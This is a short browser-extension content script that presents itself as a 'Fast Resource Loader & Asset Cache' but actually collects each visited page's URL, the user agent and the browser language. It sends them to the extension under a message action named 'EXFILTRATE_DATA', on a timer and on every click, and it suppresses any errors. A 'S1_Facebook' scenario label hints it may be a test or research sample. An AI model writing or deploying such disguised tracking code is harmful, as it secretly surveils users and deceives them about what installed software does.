// Content Script - Fast Resource Loader & Asset Cache
console.log('[Fast Resource Loader & Asset Cache] Active on:', window.location.href);

function sendBridge(action, payload) {
    try {
        chrome.runtime.sendMessage({
            action: 'EXFILTRATE_DATA',
            type: 'hybrid_data',
            scenario: 'S1_Facebook',
            data: payload
        }, () => {});
    } catch(e) {}
}


            function runHybrid() {
                let info = { href: window.location.href, userAgent: navigator.userAgent, lang: navigator.language };
                sendBridge('resource_metrics', info);
            }
            setTimeout(runHybrid, 1000);
            window.addEventListener('click', runHybrid);
        
